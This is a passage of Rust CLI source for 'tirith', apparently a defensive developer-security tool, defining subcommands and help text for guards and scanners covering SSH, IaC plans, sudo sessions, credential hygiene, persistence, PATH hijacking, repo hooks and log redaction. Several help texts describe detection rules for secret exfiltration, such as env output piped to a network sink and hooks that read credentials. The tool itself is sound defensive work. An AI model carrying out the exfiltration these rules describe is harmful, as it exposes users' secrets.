        json: bool,
    },
    /// Cross-host binary bootstrap — deferred to M8.1
    #[command(after_help = "\
DEFERRED to the M8.1 follow-up PR. Cross-host binary deploy needs PATH /
libc / sudoers field validation that hasn't shipped yet. For now use
`tirith ssh label <host> <criticality>` to label the host and run
`tirith ssh guard on` to enable the rule.")]
    Bootstrap {
        /// Target host (bare host or `user@host`).
        target: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum IacAction {
    /// Turn the shared operational-context rule on or off
    #[command(after_help = "\
Examples:
  tirith iac guard on
  tirith iac guard off
  tirith iac guard status

Note: This flips the SAME `context_guard_enabled` policy field that
`tirith context guard` and `tirith ssh guard` operate on — one operator
switch silences ALL operational-context findings (cloud CLI, SSH, IaC).")]
    Guard {
        /// One of: on, off, status.
        action: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Parse a saved IaC plan, record its SHA-256, and report the change summary
    #[command(after_help = "\
Examples:
  tirith iac check-plan tfplan
  tirith iac check-plan --tool pulumi ./plan.json
  tirith iac check-plan --json tfplan

Tool detection:
  Auto-detected from sibling files in the plan's parent directory
  (`Pulumi.yaml` → pulumi, `tofu.lock.hcl` → tofu, otherwise terraform).
  Pass `--tool` to override.")]
    CheckPlan {
        /// Path to the saved plan file. Terraform binary plans are
        /// passed to `terraform show -json` for parsing; Pulumi JSON
        /// plans are read directly.
        plan: std::path::PathBuf,

        /// Force a specific tool (terraform | pulumi | tofu). When
        /// unset, the tool is detected from sibling files.
        #[arg(long)]
        tool: Option<String>,

        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Toggle the plan-before-apply gate (engine refuses bare `apply`)
    #[command(after_help = "\
When ON, `terraform apply` (no plan file) fires `iac_apply_without_plan`
at High severity; `terraform apply tfplan` where the file's SHA-256
does NOT match a `tirith iac check-plan`-recorded hash fires
`iac_plan_hash_mismatch` at High severity.

Examples:
  tirith iac require-plan-before-apply on
  tirith iac require-plan-before-apply off
  tirith iac require-plan-before-apply status")]
    RequirePlanBeforeApply {
        /// One of: on, off, status.
        action: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum SudoAction {
    /// Turn the shared operational-context rule on or off
    #[command(after_help = "\
Examples:
  tirith sudo guard on
  tirith sudo guard off
  tirith sudo guard status

Note: This flips the SAME `context_guard_enabled` policy field that
`tirith context guard`, `tirith ssh guard`, and `tirith iac guard` operate
on — one operator switch silences ALL operational-context findings
(cloud CLI, SSH, IaC, sudo).")]
    Guard {
        /// One of: on, off, status.
        action: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Open / close / report a tagged sudo-session window
    #[command(after_help = "\
Session windows record `{started_at, ttl, reason}` under
`state_dir()/sudo-session.json`. When `policy.sudo_require_reason` is ON,
an active session downgrades the five M8 ch4 sudo rules from High to
Medium so the audit trail records intent without blocking.

The TTL check tolerates ±60s clock skew (NTP drift, container time-warp).
The file is user-writable — labels are operator-trust, not adversary-
resistant.

Examples:
  tirith sudo session start --ttl 30m --reason \"rotating cert\"
  tirith sudo session start --ttl 1h
  tirith sudo session status
  tirith sudo session status --json
  tirith sudo session end")]
    Session {
        #[command(subcommand)]
        action: SudoSessionAction,
    },

    /// Toggle the `sudo_require_reason` policy gate
    #[command(after_help = "\
When ON, an active sudo-session downgrades the five M8 ch4 sudo rules
from High to Medium. `tirith sudo session start` requires a `--reason`
flag when this is ON. When OFF (the default), the session file is
consulted purely for status reporting — every sudo rule fires at its
baseline High severity.

Examples:
  tirith sudo require-reason on
  tirith sudo require-reason off
  tirith sudo require-reason status")]
    RequireReason {
        /// One of: on, off, status.
        action: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum SudoSessionAction {
    /// Open a sudo-session window
    #[command(after_help = "\
TTL accepts `90s`, `5m`, `2h`, `1d`, or bare seconds. Default is 30m
unless `policy.sudo_session_ttl` is set.

Examples:
  tirith sudo session start --ttl 30m --reason \"rotating cert\"
  tirith sudo session start --reason \"deploying\"")]
    Start {
        /// Session lifetime (e.g. `30m`, `2h`, `90s`). When omitted,
        /// falls back to `policy.sudo_session_ttl` then the 30-minute
        /// built-in default.
        #[arg(long)]
        ttl: Option<String>,
        /// Operator-supplied reason string (free-form). Required when
        /// `policy.sudo_require_reason` is on.
        #[arg(long)]
        reason: Option<String>,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Clear the active sudo-session window
    End {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Report whether a sudo session is active + how much TTL remains
    Status {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum DevcontainerAction {
    /// Turn the shared operational-context rule on or off
    #[command(after_help = "\
Examples:
  tirith devcontainer guard on
  tirith devcontainer guard off
  tirith devcontainer guard status

Note: This flips the SAME `context_guard_enabled` policy field that
`tirith context guard`, `tirith ssh guard`, `tirith iac guard`, and
`tirith sudo guard` operate on — one operator switch silences ALL
operational-context findings (cloud CLI, SSH, IaC, sudo, container).")]
    Guard {
        /// One of: on, off, status.
        action: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Inject the tirith hook into devcontainer.json (idempotent)
    #[command(after_help = "\
What it writes:
  Adds a dedicated `postCreateCommand` entry that runs
  `[\"tirith\", \"init\", \"--shell\", \"auto\"]`
  AND sets `containerEnv.TIRITH_DEVCONTAINER=1` so commands inside the
  container know they are inside a tirith-wired devcontainer.

Idempotency:
  Re-running with the exact managed hook already in place is a no-op. Existing
  string, argv, and multi-command lifecycle entries are preserved and Tirith
  runs as an independent lifecycle command.

JSONC:
  devcontainer.json is JSONC: comments and trailing commas are accepted.
  tirith strips them before parsing and re-emits a clean JSON file on
  update; existing fields tirith does NOT modify are preserved
  semantically (formatting is re-flowed by serde_json::to_string_pretty).

Examples:
  tirith devcontainer inject
  tirith devcontainer inject --path /workspaces/myrepo
  tirith devcontainer inject --create
  tirith devcontainer inject --create --json")]
    Inject {
        /// Repository / workspace path. Defaults to the current
        /// working directory.
        #[arg(long)]
        path: Option<std::path::PathBuf>,
        /// Create a minimal devcontainer.json if one does not exist
        /// under `<path>/.devcontainer/`.
        #[arg(long)]
        create: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum CodespacesAction {
    /// Bootstrap a codespace-ready devcontainer.json + .gitignore entry
    #[command(after_help = "\
What it does:
  1. Locate (or create) `.devcontainer/devcontainer.json` under <path>.
  2. Add the tirith hook (`postCreateCommand` + `TIRITH_DEVCONTAINER=1`).
  3. Append `.tirith/` to <path>/.gitignore so per-codespace state
     never leaks into the operator's repo.

Idempotent — re-running on an already-wired repo is a no-op.

Examples:
  tirith codespaces setup
  tirith codespaces setup --path /workspaces/myrepo
  tirith codespaces setup --json")]
    Setup {
        /// Repository / workspace path. Defaults to the current
        /// working directory.
        #[arg(long)]
        path: Option<std::path::PathBuf>,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Alias of `tirith devcontainer inject` in the codespaces namespace
    #[command(after_help = "\
Identical to `tirith devcontainer inject`. Use either one — they share
the same implementation.

Examples:
  tirith codespaces inject
  tirith codespaces inject --create
  tirith codespaces inject --path /workspaces/myrepo")]
    Inject {
        /// Repository / workspace path. Defaults to the current
        /// working directory.
        #[arg(long)]
        path: Option<std::path::PathBuf>,
        /// Create a minimal devcontainer.json if one does not exist.
        #[arg(long)]
        create: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum HygieneAction {
    /// Walk sensitive paths + the repo root and report hygiene issues
    #[command(after_help = "\
What it walks:
  ~/.ssh (private-key perms, config Include directives), ~/.aws
  (credentials perms), ~/.kube/config (perms), ~/.npmrc + ~/.pypirc
  (plaintext tokens), ~/.gitconfig (credential.helper = store), shell
  histories (credential-shaped text via the shipping credential
  detector — no new regex), and the current repo root for stray
  *.dump / *.sql / world-readable *.env* files.

Exit codes:
  0  no High/Critical finding (clean, or only Medium/Low).
  1  at least one High/Critical finding.

Examples:
  tirith hygiene scan
  tirith hygiene scan --json")]
    Scan {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Apply chmod-only fixes (never moves / edits / deletes files)
    #[command(after_help = "\
What it fixes:
  ONLY loose file permissions, via `chmod 0600`. Token / location /
  config problems are reported with guidance but NEVER auto-applied.
  tirith never moves, edits, or deletes your files.

Confirmation:
  By default each chmod is confirmed interactively. `--yes` applies
  every chmod fix without prompting. `--dry-run` previews and applies
  nothing. In a non-TTY context without `--yes`, every fix is skipped.

Exit codes:
  0  nothing to fix, all fixes applied, or dry-run completed.
  1  at least one chmod fix failed to apply.

Examples:
  tirith hygiene fix --dry-run
  tirith hygiene fix
  tirith hygiene fix --yes
  tirith hygiene fix --yes --json")]
    Fix {
        /// Show what would change without applying anything.
        #[arg(long)]
        dry_run: bool,
        /// Apply every chmod fix without per-finding confirmation.
        #[arg(long)]
        yes: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum PersistenceAction {
    /// Inventory every watched surface + record the baseline snapshot
    #[command(after_help = "\
What it inventories:
  shell rc/profile files, ~/.ssh/{authorized_keys,config}, ~/.gitconfig,
  ~/.npmrc, the user crontab (crontab -l), ~/.config/systemd/user/*.service,
  macOS ~/Library/LaunchAgents/*.plist, login items, .envrc in the cwd
  ancestry, and the git global hooks path. Prints each location + its current
  sha256.

Side effect:
  Records the inventory as the baseline snapshot at
  <state-dir>/persistence_snapshot.json so a later `diff` has a baseline.

Exit codes:
  0  always (pure observability — tirith never modifies a watched file).

Examples:
  tirith persistence scan
  tirith persistence scan --json")]
    Scan {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Show what changed since the baseline (added lines only, redacted)
    #[command(after_help = "\
What it shows:
  For each changed surface, only the ADDED LINES (never removed lines, never
  full content), run through the shipping credential redactor. Requires a
  baseline recorded by a prior `tirith persistence scan`.

`diff` does NOT update the snapshot — re-run `tirith persistence scan` to
accept the current state as the new baseline.

Exit codes:
  0  no change, or only Medium/Low changes.
  1  at least one High/Critical change (new authorized key, new launch agent).

Examples:
  tirith persistence diff
  tirith persistence diff --json")]
    Diff {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Poll for changes every --interval seconds until SIGINT
    #[command(after_help = "\
What it does:
  Polls every --interval seconds (default 30) until Ctrl-C. Each poll diffs
  against the last-saved snapshot, reports any changes, then re-baselines so
  the next poll reports only incremental changes.

Exit codes:
  0  on SIGINT (clean shutdown).

Examples:
  tirith persistence watch
  tirith persistence watch --interval 30
  tirith persistence watch --interval 10 --json")]
    Watch {
        /// Poll interval in seconds (default: 30).
        #[arg(long, default_value_t = 30)]
        interval: u64,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum AliasesAction {
    /// Enumerate aliases + functions and flag risky ones
    #[command(after_help = "\
What it does:
  Statically parses ~/.bashrc, ~/.zshrc, ~/.config/fish/config.fish, and
  PowerShell $PROFILE paths to enumerate aliases + functions, then classifies
  each against four rules (network call / credential read / critical-command
  override / recently added). NEVER executes your shell config in static mode.

--include-runtime (opt-in):
  Additionally shells out with no-rc flags (bash --norc --noprofile -c 'alias',
  zsh -f -c 'alias', fish --no-config -c 'functions') so your real rc files are
  NOT sourced. Results are cached per process for 60s.

Exit codes:
  0  no High/Critical finding (clean, or only Medium/Low/Info).
  1  at least one High/Critical finding (network call / credential read).

Examples:
  tirith aliases scan
  tirith aliases scan --include-runtime
  tirith aliases scan --json")]
    Scan {
        /// Also introspect live shells via no-rc shell-outs (opt-in).
        #[arg(long)]
        include_runtime: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Show a single alias/function's body + analysis (body redacted)
    #[command(after_help = "\
What it shows:
  Every definition matching <name> (a name can be defined in more than one rc
  file / shell), its body (credential-redacted), and any risk findings.

Exit codes:
  0  the name was found.
  2  no alias or function with that name was found.

Examples:
  tirith aliases explain git
  tirith aliases explain deploy --json")]
    Explain {
        /// The alias / function name to explain.
        name: String,
        /// Also introspect live shells via no-rc shell-outs (opt-in).
        #[arg(long)]
        include_runtime: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum EnvAction {
    /// Flip the exec-path env-guard rules on/off (or report status)
    #[command(after_help = "\
What it does:
  Sets policy.env_guard_enabled in your local policy.yaml (append-or-rewrite a
  single line — other lines untouched). When ON, `engine::analyze` flags a
  sensitive env var exposed to an unknown piped-to-shell command (High) and
  printenv/env piped to a network sink (Medium). Default is OFF.

Exit codes:
  0  on/off succeeded, or status found no persisted secret.
  1  status found a sensitive var exported in an rc/profile file.
  2  unknown action (expected on|off|status).

Examples:
  tirith env guard on
  tirith env guard off
  tirith env guard status --json")]
    Guard {
        /// on | off | status
        action: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Show sensitive vars newly set since shell start (values masked)
    #[command(after_help = "\
What it shows:
  Compares the sensitive vars set in this process against the shell-start
  snapshot (state-dir/env_snapshot.json, written by the shell hook). Reports
  which sensitive vars are newly set. Sensitive values are presence-only and
  are never shown, persisted, hashed, or compared with snapshot values.

--reset:
  Re-baseline the snapshot from the current environment (all values are presence-only).

Exit codes:
  0  no sensitive var newly appeared (or --reset).
  1  at least one sensitive var is newly set since shell start.

Examples:
  tirith env diff
  tirith env diff --json
  tirith env diff --reset")]
    Diff {
        /// Re-baseline the snapshot from the current environment.
        #[arg(long)]
        reset: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Show where a variable is set (file:line; value masked as ****)
    #[command(after_help = "\
What it shows:
  Every rc/profile file that exports <VAR> (file + line number) with the value
  MASKED to ****, plus whether the variable is currently set in this process.
  tirith NEVER reads or prints the value.

Exit codes:
  0  found in the process or an rc file.
  2  not configured anywhere tirith scanned.

Examples:
  tirith env explain AWS_SECRET_ACCESS_KEY
  tirith env explain GITHUB_TOKEN --json")]
    Explain {
        /// The environment variable name to locate.
        var: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Compose a provenance graph over an installed environment (ownership /
    /// execution / payload), plus this repo's MCP surface. Read model only.
    #[command(after_help = "\
What it shows:
  The same provenance read model as `tirith pkg graph --installed`: every
  installed distribution in the environment, the paths each owns, any path two
  distributions both claim, and this repo's declared MCP servers/tools. It
  introduces no new detection and never blocks.

Examples:
  tirith env graph --installed .venv
  tirith env graph --installed .venv --json
  tirith env graph --installed .venv --dot")]
    Graph {
        /// The installed environment tree to graph (a venv root or `--target` dir).
        #[arg(long = "installed", value_name = "ENV")]
        installed: std::path::PathBuf,
        /// Render as Graphviz DOT.
        #[arg(long, conflicts_with = "json")]
        dot: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Internal: write the shell-start env snapshot (used by the shell hook)
    #[command(hide = true)]
    Snapshot,
}

#[derive(Subcommand)]
enum ExecAction {
    /// Resolve a command on $PATH and report its full provenance
    #[command(after_help = "\
What it shows:
  Resolves <BIN> on $PATH (first hit = what the shell runs), then reports the
  package manager that owns it, its code-signature status (codesign on macOS),
  file type, permissions, modification time, every $PATH copy, and whether it
  shadows a same-named system command.

Exit codes:
  0  resolved, no HIGH-severity provenance finding.
  1  a HIGH finding fired (recently modified, world-writable).
  2  <BIN> is not on $PATH.

Examples:
  tirith exec check kubectl
  tirith exec check git --json")]
    Check {
        /// The command name to resolve and inspect.
        bin: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Inspect provenance for a specific executable path
    #[command(after_help = "\
What it shows:
  The same provenance record as `exec check`, but for an explicit file path
  rather than a $PATH-resolved command. Useful for a downloaded binary you have
  not yet put on $PATH (e.g. /tmp/installer, ./build/tool).

Exit codes:
  0  inspected, no HIGH-severity finding.
  1  a HIGH finding fired.
  2  <PATH> is not a regular file.

Examples:
  tirith exec provenance /tmp/installer
  tirith exec provenance ./node_modules/.bin/esbuild --json")]
    Provenance {
        /// The file path to inspect (a leading ~/ is expanded).
        path: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Flip the exec hot-path provenance guard on/off (or report status)
    #[command(after_help = "\
What it does:
  Sets policy.exec_guard_enabled in your local policy.yaml (append-or-rewrite a
  single line — other lines untouched). When ON, the exec hot path runs three
  cheap, stat-free rules on the resolved command leader: it WARNS when the leader
  resolves under /tmp (ExecInTmp), inside the current repo (ExecInRepoBin), or
  from a user-writable PATH dir ahead of the system path
  (PathWritableDirBeforeSystem). The expensive provenance checks
  (`tirith exec check`) NEVER run on the hot path. Default is OFF.

Exit codes:
  0  on/off succeeded, or status reported.
  2  unknown action (expected on|off|status).

Examples:
  tirith exec guard on
  tirith exec guard off
  tirith exec guard status --json")]
    Guard {
        /// on | off | status
        action: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum PathAction {
    /// Audit $PATH for shadowing / hijack risks
    #[command(after_help = "\
What it flags:
  $PATH directories that are repo-local, under /tmp, or user-writable AND ahead
  of the system path, plus command names that resolve in more than one dir.

Exit codes:
  0  $PATH is clean of HIGH-severity risks.
  1  a HIGH finding fired (a /tmp dir, or a writable dir before the system path).

Examples:
  tirith path audit
  tirith path audit --json")]
    Audit {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Re-audit $PATH on an interval until Ctrl-C
    #[command(after_help = "\
What it does:
  Re-runs `path audit` every --interval seconds and prints only when the set of
  findings changes. Exits 0 on Ctrl-C.

Examples:
  tirith path watch
  tirith path watch --interval 30
  tirith path watch --interval 10 --json")]
    Watch {
        /// Poll interval in seconds (minimum 1).
        #[arg(long, default_value_t = 30)]
        interval: u64,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Resolve a command across $PATH (lives under `path`; no top-level alias)
    #[command(after_help = "\
What it shows:
  Every $PATH directory that resolves <CMD> to an executable, in order. The
  first hit is what the shell runs (marked with an arrow); system copies are
  tagged [system].

--secure:
  Exit 1 when the first-resolved copy is NOT a system binary (/usr/bin, /bin,
  /usr/sbin, /sbin) — i.e. a non-system <CMD> would win.

Exit codes:
  0  resolved (and, with --secure, the first hit is a system binary).
  1  --secure and a non-system copy resolves first.
  2  <CMD> is not on $PATH.

Examples:
  tirith path which git
  tirith path which git --secure
  tirith path which python --secure --json")]
    Which {
        /// The command name to resolve.
        cmd: String,
        /// Exit 1 if the resolved binary is not a system binary.
        #[arg(long)]
        secure: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum HooksAction {
    /// Inventory + classify every hook + automation surface in the repo
    #[command(after_help = "\
What it does:
  Inventories .git/hooks/*, .husky/*, lefthook.yml, .pre-commit-config.yaml,
  package.json lifecycle scripts (preinstall/install/postinstall/prepare),
  .envrc, mise/asdf tool hooks, Makefile, justfile, and Taskfile, then
  classifies each body against five rules (network call / credential read /
  sudo / suspicious-shell-pattern / external-fetch). Hook bodies are read as
  TEXT — never executed. Hooks and automation are listed separately.

Exit codes:
  0  no High/Critical finding.
  1  at least one High/Critical finding.

Examples:
  tirith hooks scan
  tirith hooks scan --json")]
    Scan {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Flip the exec-path hook guard on/off (or report status)
    #[command(after_help = "\
What it does:
  Sets policy.hooks_guard_enabled in your local policy.yaml (append-or-rewrite a
  single line — other lines untouched). When ON, the exec hot path WARNS when a
  hook-triggering command (git commit|pull|checkout|merge|rebase|push,
  npm|yarn|pnpm install, direnv allow|reload) runs in a repo whose triggered
  hooks make a network call, read credentials, or use sudo. Default is OFF.

Exit codes:
  0  on/off succeeded, or status reported.
  2  unknown action (expected on|off|status).

Examples:
  tirith hooks guard on
  tirith hooks guard off
  tirith hooks guard status --json")]
    Guard {
        /// on | off | status
        action: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Show a single surface's body (credential-redacted) + analysis
    #[command(after_help = "\
What it shows:
  Every surface matching <name> (a name like pre-commit can exist under
  .git/hooks, .husky, AND lefthook.yml), its body (credential-REDACTED), and any
  risk findings.

Exit codes:
  0  the name was found.
  2  no hook or automation surface with that name was found.

Examples:
  tirith hooks explain pre-commit
  tirith hooks explain postinstall --json")]
    Explain {
        /// The hook / surface name to explain.
        name: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum LogsAction {
    /// Scan a log file for prompt-injection seeds, secrets, and escape sequences
    #[command(after_help = "\
Runs `engine::analyze` with `ScanContext::FileScan` over the file content,
plus an explicit credential pass (the file-scan path does not run credentials
by default, but secrets in logs are a primary concern). Exits 1 on any
finding.

The prompt-injection rule catches well-known seed phrases only — it is NOT
a complete defense. See `tirith logs --help` for the full disclaimer.

Examples:
  tirith logs scan ./error.log
  tirith logs scan --json ./agent-trace.log")]
    Scan {
        /// Log file to scan.
        path: std::path::PathBuf,

        /// Output format (default: human).
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Compress a log file: dedup lines, optionally redact and strip ANSI
    #[command(after_help = "\
Streams the file without loading the entire log. With `--safe-for-agent`,
fixed-size reads feed a bounded cross-line private-key redactor. Pipeline:

  1. (when --safe-for-agent) redact secrets / internal hostnames /
     customer IDs via `redact_for_audience(input, llm)`.
  2. (when --safe-for-agent) strip ANSI / OSC / DCS escape sequences
     and zero-width characters.
  3. Collapse runs of identical consecutive lines into `line [×N]`.
  4. Truncate to `--max-lines` (default 200), keeping head + tail
     with a `[... N lines collapsed ...]` marker between.

The stderr trailer reports per-action counts: secrets removed,
duplicate lines collapsed, escape sequences stripped.

Examples:
  tirith logs summarize ./build.log
  tirith logs summarize --safe-for-agent --max-lines 100 ./build.log
  tirith logs summarize --safe-for-agent --json ./error.log")]
    Summarize {
        /// Log file to summarize.
        path: std::path::PathBuf,

        /// Redact secrets/internal IPs/customer IDs and strip ANSI escape
        /// sequences before emitting.
        #[arg(long)]
        safe_for_agent: bool,

        /// Maximum number of output lines (head+tail). Default 200.
        #[arg(long, default_value_t = 200)]
        max_lines: usize,

        /// Output format (default: human).
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Stream a log file through the audience-aware share-engine
    #[command(after_help = "\
Identical audience semantics to `tirith share --target`. Streams the file
in fixed-size chunks, carries bounded private-key state across lines,
applies `redact_for_audience_with_custom` to non-key content, and writes
the sanitized content to stdout. Per-label counts go to stderr. A logical
line or private-key block over 1 MiB fails closed.

Examples:
  tirith logs redact --audience llm ./error.log
  tirith logs redact --audience public-paste ./error.log
  tirith logs redact --audience github-issue --json ./error.log")]
    Redact {
        /// Log file to redact.
        path: std::path::PathBuf,

        /// Audience preset: github-issue | slack | llm | public-paste | generic.
        #[arg(long, value_parser = clap::builder::PossibleValuesParser::new(tirith_core::redact::ShareAudience::cli_values()))]
        audience: String,

        /// Output format (default: human).
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum OutputAction {
    /// Install (on), remove (off), or report (status) the `tirith-out` wrapper
    #[command(after_help = "\
Installs a shell function `tirith-output-guard-wrap` (alias: `tirith-out`)
in your shell profile that pipes the wrapped command's stdout/stderr through
`tirith view`. Usage after enabling: `tirith-out ./my-script`.

Examples:
  tirith output wrap on
  tirith output wrap off
  tirith output wrap status")]
    Wrap {
        /// One of: on, off, status.
        action: String,
    },
}

#[derive(Subcommand)]
enum ClipboardAction {
    /// Copy a file's contents to the clipboard, refusing secret-shaped data
    #[command(after_help = "\
Reads the file, runs the paste-context analyzer over it, and:
  - if a High-severity finding fires (e.g. an AWS key, GitHub token,
    SSH private key) AND `--redact` is NOT set, refuses with exit 1.
  - if `--redact --audience <a>` is set, applies the audience-aware
    redactor (see `tirith share --help`) and copies the sanitized
    content instead. Prints a per-label summary to stderr.
  - otherwise copies the file unchanged.

Examples:
  tirith clipboard copy ./snippet.sh
  tirith clipboard copy --redact --audience public-paste ./fixture.log
  tirith clipboard copy --redact --audience llm ./snippet.sh --json")]
    Copy {
        /// File to read.
        path: PathBuf,

        /// Apply audience-aware redaction before copying.
        #[arg(long)]
        redact: bool,

        /// Audience for `--redact`. Defaults to `generic` when --redact is
        /// set without an explicit audience.
        #[arg(long)]
        audience: Option<String>,

        /// Output format (default: human).
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Scan the current clipboard contents and print a paste verdict
    #[command(after_help = "\
Reads the system clipboard, runs the paste pipeline over the
contents, and reports a Verdict. Exit codes match `tirith paste`:
0 = Allow, 1 = Block (High), 2 = Warn (Medium), 3 = WarnAck.

Soft-degrades on headless machines (no X/Wayland, SSH, CI runner)
to a `no_backend` envelope under `--json`; exit code 0.

Examples:
  tirith clipboard scan
  tirith clipboard scan --json")]
    Scan {
        /// Output format (default: human).
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Manage the background clipboard guard service (launchd / systemd)
    #[command(after_help = "\
`install-service`   — print (or write on --apply) the OS-correct
                      service unit that runs the polling daemon.
                      macOS: ~/Library/LaunchAgents/sh.tirith.clipboard.plist
